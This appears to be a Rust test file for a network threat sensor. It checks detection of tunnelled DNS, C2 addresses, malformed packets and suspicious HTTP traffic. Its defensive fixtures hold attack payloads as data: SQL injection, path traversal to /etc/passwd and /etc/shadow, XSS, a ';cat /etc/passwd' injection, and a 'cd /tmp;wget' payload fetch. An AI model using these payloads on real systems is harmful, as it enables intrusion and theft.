    // mirror port are VXLAN/GENEVE/GRE, and the addresses in the outer header are tunnel
    // endpoints - our own infrastructure. Until the payload was decapsulated the sensor matched
    // those outer headers and nothing else, so every host inside the overlay was invisible: no
    // inner IP, no port, no DNS name, no HTTP host, no TLS SNI.
    let inner_dns = ipv4(17, "10.1.1.5", "10.1.1.1", &udp(40000, 53, &dns("evil.com")));
    let frame = eth(&inner_dns, 0x0800, None);

    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&vxlan("192.0.2.1", "192.0.2.2", 42, &frame), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "VXLAN hid the query inside it");

    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&geneve("192.0.2.1", "192.0.2.2", 0x6558, 8, &frame), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "GENEVE (with options) hid the query inside it");

    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&gre("192.0.2.1", "192.0.2.2", 0x0800, false, false, false, &inner_dns), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "GRE hid the query inside it");

    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&erspan("192.0.2.1", "192.0.2.2", false, &frame), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "ERSPAN II hid the mirrored frame inside it");

    // a mobile core tap: a subscriber's query inside GTP-U, with 5G's PDU Session Container (#19677)
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&gtpu("192.0.2.1", "192.0.2.2", 0x04, &[(0x85, &[0x00, 0x09])], &inner_dns), 1);
    assert_eq!(h.trails(), vec!["evil.com"], "GTP-U hid the subscriber's query inside it");
    assert_eq!(h.events()[0].src_ip, "10.1.1.5", "the subscriber, not the base station, is the source");
}

#[test]
fn erspan_i_and_iii_and_mpls_do_not_hide_the_mirrored_traffic() {
    use maltrail_sensor::packet::dlt;
    let inner_dns = ipv4(17, "10.1.1.5", "10.1.1.1", &udp(40000, 53, &dns("evil.com")));
    let frame = eth(&inner_dns, 0x0800, None);
    let detect = |packet: &[u8], ip_offset: usize| {
        let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
        h.feed(packet, 1, 0, ip_offset);
        h.trails()
    };

    // ERSPAN type I: GRE without a sequence number, the frame straight after it
    let p = gre("192.0.2.1", "192.0.2.2", 0x88be, false, false, false, &frame);
    assert_eq!(detect(&p, 0), vec!["evil.com"], "ERSPAN I");

    // ERSPAN type III with the O flag: an 8-byte platform sub-header after the 12-byte header
    let mut iii = vec![0x20, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x01];
    iii.extend_from_slice(&[0x0c, 0, 0, 0, 0, 0, 0, 0]);
    iii.extend_from_slice(&frame);
    let p = gre("192.0.2.1", "192.0.2.2", 0x22eb, false, false, true, &iii);
    assert_eq!(detect(&p, 0), vec!["evil.com"], "ERSPAN III with platform sub-header");

    // MPLS inside GRE
    let p = gre("192.0.2.1", "192.0.2.2", 0x8847, false, false, false, &mpls(&[16], &inner_dns));
    assert_eq!(detect(&p, 0), vec!["evil.com"], "MPLS in GRE");

    // MPLS on the wire, IP and an Ethernet pseudowire, resolved the way the capture loop does
    let mut pw = vec![0, 0, 0, 0];
    pw.extend_from_slice(&frame);
    for (what, f) in [
        ("MPLS, 2 labels", eth(&mpls(&[100, 200], &inner_dns), 0x8847, None)),
        ("EoMPLS", eth(&mpls(&[16, 17], &pw), 0x8847, None)),
    ] {
        let off = dlt::ip_offset(dlt::DLT_EN10MB, &f, 14).unwrap_or_else(|| panic!("{what}: no IP found"));
        assert_eq!(detect(&f, off), vec!["evil.com"], "{what}");
    }
}

#[test]
fn a_tunnel_does_not_hide_an_inner_ip_or_port_trail() {
    // the same evasion seen from the trail type: with the inner header unreachable, an IP:port
    // trail on a host inside the overlay can never fire
    let inner = ipv4(6, "10.1.1.5", "10.9.9.9", &tcp(50000, 443, 0x02, b""));
    let mut h = trails(&[("10.9.9.9:443", "c2 (dummy)", "ref")]);
    h.feed_ip(&vxlan("192.0.2.1", "192.0.2.2", 7, &eth(&inner, 0x0800, None)), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail, "10.9.9.9:443 (no answer)");
}

#[test]
fn ipv6_addr_port_trail() {
    let mut h = trails(&[("[dead::beef]:443", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv6(6, "dead::1", "dead::beef", &tcp(50000, 443, 0x02, b"")), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail_type, "IPORT", "an IPv6 IP:port trail must not be typed as IP");
    assert_eq!(events[0].trail, "[dead::beef]:443 (no answer)");
}

#[test]
fn ipv6_trails_match_however_the_address_is_spelled() {
    // MythicRatatoskr's hardcoded C&C (ESET), as reports write it. The renderer zero-pads an address
    // without a zero group (0201:...), and the loader accepted only that text, so the trail as
    // published matched nothing - silently, as a plain IP or with its port.
    let c2 = "201:b479:2771:8df4:b5eb:d007:63b0:2838";
    for (trail, port_only) in [
        ("[201:b479:2771:8df4:b5eb:d007:63b0:2838]:8080", true),
        ("[0201:B479:2771:8DF4:B5EB:D007:63B0:2838]:8080", true),
        ("[0201:b479:2771:8df4:b5eb:d007:63b0:2838]:8080", true),
        ("201:b479:2771:8df4:b5eb:d007:63b0:2838", false),
        ("0201:b479:2771:8df4:b5eb:d007:63b0:2838", false),
    ] {
        let mut h = trails(&[(trail, "c2 (dummy)", "ref")]);
        h.feed_ip(&ipv6(6, "dead::1", c2, &tcp(50000, 8080, 0x02, b"")), 1);
        h.feed_ip(&ipv6(6, "dead::1", c2, &tcp(50001, 443, 0x02, b"")), 2);
        let got: Vec<_> = h.events().iter().map(|e| (e.trail_type.clone(), e.trail.clone())).collect();
        // what is reported is the address as rendered from the packet, whatever the trail's spelling
        let mut want =
            vec![("IPORT".to_string(), "[0201:b479:2771:8df4:b5eb:d007:63b0:2838]:8080 (no answer)".to_string())];
        if !port_only {
            want = vec![("IP".to_string(), "0201:b479:2771:8df4:b5eb:d007:63b0:2838 (no answer)".to_string()); 2];
        }
        assert_eq!(got, want, "trail {trail}");
    }

    // and a compressible address written out in full
    let mut h = trails(&[("[2001:41d0:404:200:0:0:0:7f9]:443", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv6(6, "dead::1", "2001:41d0:404:200::7f9", &tcp(50000, 443, 0x02, b"")), 1);
    assert_eq!(h.trails(), vec!["[2001:41d0:404:200::7f9]:443 (no answer)"]);

    // IPv4 is not respelled: a zero-padded octet is another text, not the same address
    let mut h = trails(&[("010.9.9.9:443", "c2 (dummy)", "ref"), ("010.9.9.9", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv4(6, "10.1.1.5", "10.9.9.9", &tcp(50000, 443, 0x02, b"")), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
    // nor is a port: [addr]:0443 is not the rendering of port 443
    let mut h = trails(&[("[dead::beef]:0443", "c2 (dummy)", "ref")]);
    h.feed_ip(&ipv6(6, "dead::1", "dead::beef", &tcp(50000, 443, 0x02, b"")), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn vlan_tagged_frames_are_followed() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    let inner = ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b""));
    let frame = eth(&inner, 0x0800, Some(100));
    h.feed(&frame, 1, 0, 18);
    assert_eq!(h.trails(), vec!["66.66.66.66 (no answer)"]);
}

// --- malformed input -------------------------------------------------------------

#[test]
fn malformed_dns_is_silent_and_logs_nothing() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    let header = |flags: u16, qd: u16, an: u16| {
        let mut v = Vec::new();
        v.extend_from_slice(&0x1234u16.to_be_bytes());
        v.extend_from_slice(&flags.to_be_bytes());
        v.extend_from_slice(&qd.to_be_bytes());
        v.extend_from_slice(&an.to_be_bytes());
        v.extend_from_slice(&[0, 0, 0, 0]);
        v
    };
    let mut payloads: Vec<Vec<u8>> = vec![
        header(0x0100, 1, 0),
        [header(0x0100, 1, 0), b"\x04evil\x03com".to_vec()].concat(),
        [header(0x0100, 1, 0), vec![0x3f], b"AAAAA".to_vec()].concat(),
        [header(0x0100, 1, 0), vec![0xc0, 0x0c]].concat(),
        [header(0x8080, 1, 1), b"\x04evil\x03com\x00".to_vec(), vec![0, 1, 0, 1]].concat(),
        vec![0x00, 0x01, 0x02],
        vec![],
    ];
    payloads.push(vec![0xffu8; 300]);
    for (i, payload) in payloads.iter().enumerate() {
        h.feed_ip(&ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000 + i as u16, 53, payload)), 1 + i as u64);
    }
    assert!(h.events().is_empty(), "{:?}", h.events());
    assert!(h.errors().is_empty(), "malformed DNS must not reach the error log: {:?}", h.errors());
}

#[test]
fn truncated_packets_never_panic() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    let full = ipv4(6, "10.0.0.5", "66.66.66.66", &tcp(50000, 443, 0x02, b"GET / HTTP/1.1\r\nHost: x\r\n\r\n"));
    for n in 0..full.len() {
        h.feed_ip(&full[..n], 1);
    }
    let dnsfull = ipv4(17, "10.0.0.5", "8.8.8.8", &udp(40000, 53, &dns("evil.com")));
    for n in 0..dnsfull.len() {
        h.feed_ip(&dnsfull[..n], 2);
    }
    assert!(h.errors().is_empty(), "{:?}", h.errors());
}

#[test]
fn hostile_byte_patterns_never_panic() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    for pattern in [0x00u8, 0x45, 0x60, 0xff, 0x0a, 0x22] {
        for n in [0usize, 1, 8, 20, 40, 60, 200, 1500, 2000] {
            h.feed_ip(&vec![pattern; n], 1);
        }
    }
    assert!(h.errors().is_empty(), "{:?}", h.errors());
}

// --- HTTP ------------------------------------------------------------------------

fn http_packet(payload: &[u8], dst: &str, sport: u16) -> Vec<u8> {
    ipv4(6, "10.0.0.5", dst, &tcp(sport, 80, 0x18, payload))
}

#[test]
fn http_host_matches_bad_domain() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&http_packet(&http_get("/x", Some("evil.com"), "curl/8"), "66.66.66.66", 50000), 1);
    let dns_events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "DNS").collect();
    assert_eq!(dns_events.len(), 1, "{dns_events:?}");
    assert_eq!(dns_events[0].trail, "evil.com");
}

#[test]
fn http_to_bad_dst_ip_annotates_the_host() {
    let mut h = trails(&[("66.66.66.66", "badnet (dummy)", "ref")]);
    h.feed_ip(&http_packet(&http_get("/x", Some("evil.com"), "curl/8"), "66.66.66.66", 50000), 1);
    let ip_events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "IP").collect();
    assert_eq!(ip_events.len(), 1, "{ip_events:?}");
    assert_eq!(ip_events[0].trail, "66.66.66.66 (evil.com)");
}

#[test]
fn http_url_path_trail() {
    let mut h = trails(&[("/malicious-login.php", MALWARE.0, "(static)")]);
    h.feed_ip(
        &http_packet(&http_get("/malicious-login.php", Some("victim.example"), "curl/8"), "203.0.113.10", 50000),
        1,
    );
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].trail_type, "URL");
    assert_eq!(events[0].trail, "(victim.example)/malicious-login.php");
}

#[test]
fn http_host_plus_path_trail() {
    let mut h = trails(&[("evil-url.example/bad/path", MALWARE.0, "(static)")]);
    h.feed_ip(&http_packet(&http_get("/bad/path", Some("evil-url.example"), "curl/8"), "203.0.113.11", 50000), 1);
    assert_eq!(h.trails(), vec!["evil-url.example/bad/path"]);
}

// #19622: an architecture-tagged path under a bare-IP Host is an IoT dropper URL - but only when
// one of OUR hosts fetched it. The guard used to look at the destination alone, so somebody else's
// traffic passing the sensor was filed as our infection, at HIGH severity.
#[test]
fn iot_dropper_fetched_by_our_host_is_reported() {
    for host in ["198.51.100.99", "198.51.100.99:8080", "[2001:db8::99]", "[2001:db8::99]:8080"] {
        let mut h = trails(&[]);
        h.feed_ip(&http_packet(&http_get("/mirai.x86", Some(host), "curl/8"), "198.51.100.99", 50000), 1);
        let hits: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("iot-malware download")).collect();
        assert_eq!(hits.len(), 1, "our own host fetching a dropper must be reported ({host}): {hits:?}");
    }
}

// The name of the malware says more than the guess, and one request is one event.
#[test]
fn iot_dropper_from_a_listed_server_has_its_name() {
    for trail in ["198.51.100.99/", "198.51.100.99/mirai.x86", "/mirai.x86"] {
        for host in ["198.51.100.99", "198.51.100.99:8080"] {
            let mut h = trails(&[(trail, "elf mirai (malware)", "(static)")]);
            h.feed_ip(&http_packet(&http_get("/mirai.x86", Some(host), "curl/8"), "198.51.100.99", 50000), 1);
            let infos: Vec<_> = h.events().into_iter().map(|e| e.info).collect();
            assert_eq!(infos, vec!["elf mirai (malware)"], "{trail} {host}");
        }
    }
}

#[test]
fn iot_dropper_between_two_outsiders_is_silent() {
    let mut h = trails(&[]);
    // neither endpoint is ours: an external client fetching from an external server
    let payload = http_get("/mirai.x86", Some("198.51.100.99"), "curl/8");
    h.feed_ip(&ipv4(6, "203.0.113.7", "198.51.100.99", &tcp(50000, 80, 0x18, &payload)), 1);
    let hits: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("iot-malware download")).collect();
    assert!(hits.is_empty(), "somebody else's traffic reported as our infection: {hits:?}");
}

#[test]
fn http_clean_request_is_silent() {
    let mut h = trails(&[("evil.com", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&http_packet(&http_get("/", Some("good.example"), "curl/8"), "1.1.1.1", 50000), 1);
    assert!(h.events().is_empty(), "{:?}", h.events());
}

#[test]
fn http_missing_host_header_heuristic() {
    let mut h = Harness::with_options(
        &[],
        HarnessOptions { use_heuristics: true, check_missing_host: true, check_host_domains: true, extra: vec![] },
    );
    h.feed_ip(&http_packet(&http_get("/admin.php", None, "x"), "66.66.66.66", 50001), 1);
    let http_events: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "HTTP").collect();
    assert_eq!(http_events.len(), 1, "{http_events:?}");
    assert!(http_events[0].info.contains("missing host"), "{http_events:?}");
    assert_eq!(http_events[0].trail, "66.66.66.66/admin.php");
}

#[test]
fn http_suspicious_request_regexes() {
    let cases: [(&str, &str, &str); 5] = [
        ("/items.php?id=1%20UNION%20ALL%20SELECT%20a,b%20FROM%20users", "sqli.example", "potential sql injection"),
        ("/download?file=../../../../etc/passwd", "trav.example", "potential directory traversal"),
        ("/search?q=<script>alert(1)</script>", "xss.example", "potential xss injection"),
        ("/cgi?cmd=;cat%20/etc/passwd", "rce.example", "potential remote code execution"),
        ("/x?tpl=${7*7}", "ssti.example", "potential ssti injection"),
    ];
    for (i, (path, host, expected)) in cases.iter().enumerate() {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        h.feed_ip(&http_packet(&http_get(path, Some(host), "curl/8"), "203.0.113.12", 50000 + i as u16), 1);
        let events = h.events();
        assert!(events.iter().any(|e| e.info.contains(expected)), "expected {expected:?} for {path:?}, got {events:?}");
    }
}

/// The server's answer to a flagged request is annotated on its trail - a fact, not a verdict: plenty of
/// servers answer 200 to anything. Without an answer on that connection the trail is what it always was.
#[test]
fn a_flagged_request_carries_the_servers_status_code() {
    let request = |sport: u16| {
        http_packet(
            &http_get("/download?file=../../../../etc/passwd", Some("trav.example"), "curl/8"),
            "203.0.113.12",
            sport,
        )
    };
    let response = |sport: u16, status: &str| {
        let body = format!("HTTP/1.1 {status}\r\nContent-Length: 0\r\n\r\n");
        ipv4(6, "203.0.113.12", "10.0.0.5", &tcp(80, sport, 0x18, body.as_bytes()))
    };
    let trail_of = |packets: &[Vec<u8>]| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for packet in packets {
            h.feed_ip(packet, 1);
        }
        let events = h.events();
        let hit = events.iter().find(|e| e.info.contains("directory traversal"));
        hit.unwrap_or_else(|| panic!("no traversal event in {events:?}")).trail.clone()
    };
    let bare = trail_of(&[request(50000)]);
    assert!(!bare.contains("(HTTP"), "no response, no status: {bare}");
    assert_eq!(trail_of(&[request(50000), response(50000, "404 Not Found")]), format!("{bare} (HTTP 404)"));
    assert_eq!(trail_of(&[request(50000), response(50000, "200 OK")]), format!("{bare} (HTTP 200)"));
    assert_eq!(trail_of(&[request(50000), response(50000, "2000 Nope")]), bare, "not a status line");
    assert_eq!(trail_of(&[request(50000), response(50001, "200 OK")]), bare, "another connection's answer");
    // "100 Continue" (Expect: 100-continue, curl's default for a larger POST) is interim: the real answer follows
    assert_eq!(
        trail_of(&[request(50000), response(50000, "100 Continue"), response(50000, "403 Forbidden")]),
        format!("{bare} (HTTP 403)")
    );
}

#[test]
fn a_request_sent_again_is_not_another_one() {
    // TCP sends a segment again when its acknowledgement is late, also after the answer has passed: that was a
    // second attack in the log, "how it ended was not seen"
    let request = |seq: u32, path: &str| {
        let body = http_get(path, Some("trav.example"), "curl/8");
        ipv4(6, "10.0.0.5", "203.0.113.12", &tcp_seq(50000, 80, 0x18, seq, &body))
    };
    let response = |ack: u32| {
        let mut segment = tcp(80, 50000, 0x18, b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n");
        segment[8..12].copy_from_slice(&ack.to_be_bytes());
        ipv4(6, "203.0.113.12", "10.0.0.5", &segment)
    };
    let trails = |packets: &[(Vec<u8>, u64)]| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        packets.iter().for_each(|(packet, sec)| h.feed_ip(packet, *sec));
        h.events().into_iter().map(|e| e.trail).collect::<Vec<_>>()
    };
    let (one, end) = ("/a?file=../../../../etc/passwd", 1000 + 200);
    let answered = "trav.example(/a?file=../../../../etc/passwd) (HTTP 404)";
    assert_eq!(trails(&[(request(1000, one), 1), (response(end), 1), (request(1000, one), 2)]), [answered]);
    assert_eq!(trails(&[(request(1000, one), 1), (request(1000, one), 1), (response(end), 1)]), [answered]);
    // the controls: the next request of the connection, and a new connection from the same port
    assert_eq!(
        trails(&[(request(1000, one), 1), (response(end), 1), (request(end, one), 2), (response(end + 200), 2)]).len(),
        2
    );
    assert_eq!(trails(&[(request(1000, one), 1), (response(end), 1), (request(900_000, one), 2)]).len(), 2);
}

#[test]
fn pipelined_requests_each_get_their_own_status() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for path in ["/a?file=../../../../etc/passwd", "/b?file=../../../../etc/shadow"] {
        h.feed_ip(&http_packet(&http_get(path, Some("trav.example"), "curl/8"), "203.0.113.12", 50000), 1);
    }
    for status in ["404 Not Found", "200 OK"] {
        let body = format!("HTTP/1.1 {status}\r\nContent-Length: 0\r\n\r\n");
        h.feed_ip(&ipv4(6, "203.0.113.12", "10.0.0.5", &tcp(80, 50000, 0x18, body.as_bytes())), 1);
    }
    let mut trails: Vec<String> = h.events().into_iter().map(|e| e.trail).collect();
    trails.sort();
    assert_eq!(
        trails,
        [
            "trav.example(/a?file=../../../../etc/passwd) (HTTP 404)",
            "trav.example(/b?file=../../../../etc/shadow) (HTTP 200)"
        ]
    );
}

#[test]
fn http_direct_download_heuristic() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    h.feed_ip(&http_packet(&http_get("/setup.exe", Some("dl.example"), "curl/8"), "203.0.113.17", 50000), 1);
    let events = h.events();
    assert!(events.iter().any(|e| e.info.contains("direct .exe download")), "{events:?}");
    assert_eq!(events[0].trail, "dl.example(/setup.exe)");
    // Negative control for the test below: with no forwarded-for header the source is the
    // packet's own address and nothing is appended.
    assert_eq!(events[0].src_ip, "10.0.0.5");
}

#[test]
fn http_forwarded_for_is_appended_to_the_source() {
    // A request arriving through a CDN or reverse proxy carries the real client in a
    // forwarded-for header, and the event has to name it or the detection points at the proxy.
    // Any of the three header names, in any case, and the search is over the RAW packet bytes.
    for header in ["X-Forwarded-For", "x-forwarded-for", "True-Client-IP", "CF-Connecting-IP"] {
        let request = format!(
            "GET /setup.exe HTTP/1.1\r\nHost: dl.example\r\n{header}: 198.51.100.9\r\n\
             User-Agent: curl/8\r\nAccept: */*\r\n\r\n"
        );
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        h.feed_ip(&http_packet(request.as_bytes(), "203.0.113.17", 50000), 1);
        let events = h.events();
        assert!(events.iter().any(|e| e.info.contains("direct .exe download")), "{header}: {events:?}");
        assert_eq!(events[0].src_ip, "10.0.0.5,198.51.100.9", "{header}");
    }

    // A header that merely looks similar must not be picked up.
    let request = "GET /setup.exe HTTP/1.1\r\nHost: dl.example\r\nX-Forwarded-Host: 198.51.100.9\r\n\
                   User-Agent: curl/8\r\nAccept: */*\r\n\r\n";
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    h.feed_ip(&http_packet(request.as_bytes(), "203.0.113.17", 50000), 1);
    assert_eq!(h.events()[0].src_ip, "10.0.0.5");
}

#[test]
fn an_ipv6_forwarded_client_is_named_whole() {
    // `[0-9.]+` stopped at the first hex letter: Cloudflare's CF-Connecting-IP: 2a02:... was logged
    // as the client "2" (17 of 244 events on tripice, 2026-12-21). Anything that is not an address
    // names no client at all.
    for (value, want) in [
        ("2a02:8388:1:2::9", "10.0.0.5,2a02:8388:1:2::9"),
        ("198.51.100.9", "10.0.0.5,198.51.100.9"),
        ("cafe", "10.0.0.5"),
        ("2", "10.0.0.5"),
    ] {
        let request = format!("GET /wso.php HTTP/1.1\r\nHost: shop.example\r\nCF-Connecting-IP: {value}\r\n\r\n");
        let mut h = trails(&[("shop.example/wso.php", MALWARE.0, MALWARE.1)]);
        h.feed_ip(&http_packet(request.as_bytes(), "203.0.113.17", 50000), 1);
        let events = h.events();
        assert_eq!(events.len(), 1, "{value}: {events:?}");
        assert_eq!(events[0].src_ip, want, "{value}");
    }
}

#[test]
fn a_static_url_hit_names_the_forwarded_client_too() {
    // Behind a CDN the packet's source is the edge, shared by every visitor; a listed URL's event named the
    // edge alone while the heuristics' named the client, and the server handed the edge to fail2ban.
    let request = "GET /wso.php HTTP/1.1\r\nHost: shop.example\r\nCF-Connecting-IP: 198.51.100.9\r\n\r\n";
    let mut h = trails(&[("shop.example/wso.php", MALWARE.0, MALWARE.1)]);
    h.feed_ip(&http_packet(request.as_bytes(), "203.0.113.17", 50000), 1);
    let events = h.events();
    assert_eq!(events.len(), 1, "{events:?}");
    assert_eq!(events[0].src_ip, "10.0.0.5,198.51.100.9");
}

#[test]
fn http_suspicious_user_agent() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    h.feed_ip(&http_packet(&http_get("/", Some("ua.example"), "masscan/1.0"), "203.0.113.19", 50000), 1);
    let ua: Vec<_> = h.events().into_iter().filter(|e| e.trail_type == "UA").collect();
    assert_eq!(ua.len(), 1, "{ua:?}");
    assert!(ua[0].info.contains("user agent (suspicious)"));
    assert!(ua[0].trail.contains("masscan"), "{:?}", ua[0].trail);
}

#[test]
fn http_whitelisted_user_agent_is_silent() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    // WHITELIST_UA_REGEX carries "Sophos"; the suspicious pattern must not win
    h.feed_ip(&http_packet(&http_get("/", Some("ua.example"), "Sophos masscan/1.0"), "203.0.113.19", 50000), 1);
    assert!(h.events().iter().all(|e| e.trail_type != "UA"), "{:?}", h.events());
}

#[test]
fn http_post_body_is_scanned() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let body = "POST /submit HTTP/1.1\r\nHost: postsqli.example\r\n\r\nq=1 UNION ALL SELECT pwd FROM users";
    h.feed_ip(&http_packet(body.as_bytes(), "203.0.113.16", 50000), 1);
    let events = h.events();
    assert!(events.iter().any(|e| e.info.contains("potential sql injection")), "{events:?}");
    assert!(events[0].trail.starts_with("postsqli.example("), "{:?}", events[0].trail);
}

#[test]
fn http_response_heuristics() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let sinkhole = b"HTTP/1.1 200 OK\r\nServer: sinkhole\r\n\r\n";
    h.feed_ip(&ipv4(6, "203.0.113.20", "10.0.0.5", &tcp(80, 50000, 0x18, sinkhole)), 1);
    let ct = b"HTTP/1.1 200 OK\r\nContent-Type: application/x-sh\r\n\r\n#!/bin/sh";
    h.feed_ip(&ipv4(6, "203.0.113.21", "10.0.0.5", &tcp(80, 50001, 0x18, ct)), 2);
    let title = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html><title>Domain Seized</title></html>";
    h.feed_ip(&ipv4(6, "203.0.113.22", "10.0.0.5", &tcp(80, 50002, 0x18, title)), 3);
    let infos: Vec<String> = h.events().into_iter().map(|e| e.info).collect();
    assert!(infos.iter().any(|i| i.contains("sinkhole response")), "{infos:?}");
    assert!(infos.iter().any(|i| i.contains("content type (suspicious)")), "{infos:?}");
    assert!(infos.iter().any(|i| i.contains("seized domain")), "{infos:?}");
    // the device that asked is the one to look at, not the server that answered
    assert!(h.events().iter().all(|e| e.src_ip == "10.0.0.5"), "{:?}", h.events());
}

#[test]
fn a_forwarded_address_of_the_visitors_own_network_is_not_our_device() {
    // anybody can send "X-Forwarded-For: 10.0.0.9", and the attack was put on our 10.0.0.9
    for (from, claims, want) in [
        ("198.51.100.7", "10.0.0.9", "198.51.100.7"),
        ("198.51.100.7", "203.0.113.4", "198.51.100.7,203.0.113.4"),
        ("10.0.0.2", "10.0.0.9", "10.0.0.2,10.0.0.9"), // a proxy of ours names its client
    ] {
        let request = format!(
            "GET /x?f=../../../../etc/passwd HTTP/1.1\r\nHost: shop.example\r\nX-Forwarded-For: {claims}\r\n\r\n"
        );
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        h.feed_ip(&ipv4(6, from, "10.0.0.5", &tcp(50000, 80, 0x18, request.as_bytes())), 1);
        let events = h.events();
        assert!(!events.is_empty() && events.iter().all(|e| e.src_ip == want), "{from} {claims}: {events:?}");
    }
}

#[test]
fn a_shell_command_with_plus_signs_is_the_same_command() {
    for path in ["/shell?cd+/tmp;wget+http://198.51.100.9/jaws", "/shell?cd%20/tmp;wget%20http://198.51.100.9/jaws"] {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        let request = http_get(path, Some("shop.example"), "curl/8");
        h.feed_ip(&ipv4(6, "198.51.100.7", "10.0.0.5", &tcp(50000, 80, 0x18, &request)), 1);
        assert!(h.events().iter().any(|e| e.info.contains("remote code execution")), "{path}: {:?}", h.events());
    }
}

#[test]
fn a_listed_malware_address_that_knocks_is_no_infection() {
    let listed = [("6.6.6.6", MALWARE.0, MALWARE.1), ("evil.com", MALWARE.0, MALWARE.1)];
    let echo = [8u8, 0, 0, 0, 0, 1, 0, 1, b'a', b'b'];
    let count = |proto: u8, src: &str, dst: &str, payload: &[u8]| {
        let mut h = trails(&listed);
        h.feed_ip(&ipv4(proto, src, dst, payload), 1);
        h.events().len()
    };
    let (ask, clean) = (udp(40000, 53, &dns("evil.com")), udp(40000, 53, &dns("clean.com")));
    assert_eq!((count(1, "6.6.6.6", "10.0.0.5", &echo), count(1, "10.0.0.5", "6.6.6.6", &echo)), (0, 1), "a ping");
    assert_eq!(count(17, "6.6.6.6", "10.0.0.5", &clean), 0, "a question to our DNS server");
    // a stranger who asks our DNS server for a listed name, and a device of ours that does
    assert_eq!((count(17, "198.51.100.7", "10.0.0.5", &ask), count(17, "10.0.0.7", "10.0.0.5", &ask)), (0, 1));
}

#[test]
fn an_answer_is_not_a_second_threat() {
    let mut h = trails(&[("6.6.6.6", "bad reputation (suspicious)", "(static)")]);
    for i in 0..3u64 {
        h.feed_ip(&ipv4(17, "10.0.0.5", "6.6.6.6", &udp(40000, 7777, b"ask")), 100 + 2 * i);
        h.feed_ip(&ipv4(17, "6.6.6.6", "10.0.0.5", &udp(7777, 40000, b"answer")), 101 + 2 * i);
    }
    let events = h.events();
    assert!(!events.is_empty() && events.iter().all(|e| e.src_ip == "10.0.0.5"), "{events:?}");
}

#[test]
fn http_title_without_closing_tag_is_not_a_trail() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    let body = format!("HTTP/1.1 200 OK\r\n\r\n<title>Domain Seized{}", "A".repeat(500));
    h.feed_ip(&ipv4(6, "203.0.113.23", "10.0.0.5", &tcp(80, 50003, 0x18, body.as_bytes())), 1);
    assert!(h.events().is_empty(), "an unterminated <title> must not become a multi-KB trail");
}

// --- heuristics ------------------------------------------------------------------

#[test]
fn a_listed_scanner_keeps_its_port_scan_verdict() {
    // #782: the port scan's trail is the scanner's address - the same trail as the feed listing
    // it - and the two were condensed/throttled as one, logged only as "known attacker"
    let mut h =
        Harness::with_options(&[("203.0.113.9", "known attacker", "alienvault.com")], HarnessOptions::heuristics());
    for i in 0..20u16 {
        let packet = eth(&ipv4(6, "203.0.113.9", "198.51.100.7", &tcp(40000 + i, 1000 + i, 0x02, b"")), 0x0800, None);
        h.feed(&packet, i as u64, 0, 14);
    }
    let tick = eth(&ipv4(17, "203.0.113.9", "192.0.2.2", &udp(1, 2, &[0u8; 8])), 0x0800, None);
    h.feed(&tick, 22, 0, 14);
    let infos: Vec<_> = h.events().into_iter().filter(|e| e.trail == "203.0.113.9").map(|e| e.info).collect();
    assert!(infos.iter().any(|i| i == "known attacker"), "{infos:?}");
    assert!(infos.iter().any(|i| i.contains("potential port scanning")), "{infos:?}");
}

#[test]
fn slow_port_scan_is_detected_once_per_window() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..20u16 {
        let packet = eth(&ipv4(6, "203.0.113.9", "198.51.100.7", &tcp(40000 + i, 1000 + i, 0x02, b"")), 0x0800, None);
        h.feed(&packet, i as u64, 0, 14);
